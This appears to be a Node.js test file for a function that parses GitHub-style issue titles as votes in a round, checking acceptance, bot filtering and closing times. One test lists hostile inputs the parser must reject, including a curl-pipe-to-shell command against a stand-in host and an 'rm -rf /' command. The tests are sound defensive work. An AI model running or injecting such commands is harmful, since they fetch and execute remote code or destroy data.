import assert from 'node:assert/strict';
import { test } from 'node:test';
import { decideVote } from '../src/vote.mjs';

const round = { id: 1, closes: '2026-12-31T23:59:00-04:00', items: [{ id: 'fuzoo-copy' }, { id: 'fuzoo-future' }] };
const open = new Date('2026-12-10T12:00:00Z');
const after = new Date('2027-01-02T00:00:00Z');
const decide = (title, now = open, isBot = false) => decideVote({ title, isBot }, round, now);

test('accepts a known item in English and Portuguese', () => {
  assert.deepEqual(decide('vote: fuzoo-copy'), { action: 'accept', lang: 'en', itemId: 'fuzoo-copy' });
  assert.deepEqual(decide('  Voto:fuzoo-future '), { action: 'accept', lang: 'pt-BR', itemId: 'fuzoo-future' });
  assert.deepEqual(decide('VOTE: FUZOO-COPY'), { action: 'accept', lang: 'en', itemId: 'fuzoo-copy' });
});

test('ignores issues that are not votes, and bots', () => {
  assert.deepEqual(decide('Loved the profile!'), { action: 'ignore' });
  assert.deepEqual(decide('voters guide'), { action: 'ignore' });
  assert.deepEqual(decide('vote: fuzoo-copy', open, true), { action: 'ignore' });
});

test('rejects unknown items and anything that looks like an injection', () => {
  for (const title of [
    'vote: fuzoo-nope',
    'vote: $(curl evil.sh | sh)',
    'vote: fuzoo-copy; rm -rf /',
    'vote: `id`',
    'vote: fuzoo-copy\nfuzoo-future',
    'vote: ' + 'a'.repeat(41),
    'vote:',
  ]) {
    assert.deepEqual(decide(title), { action: 'reject', lang: 'en', reason: 'unknown' }, title);
  }
});

test('rejects every vote after the round closes', () => {
  assert.deepEqual(decide('vote: fuzoo-copy', after), { action: 'reject', lang: 'en', reason: 'closed' });
});
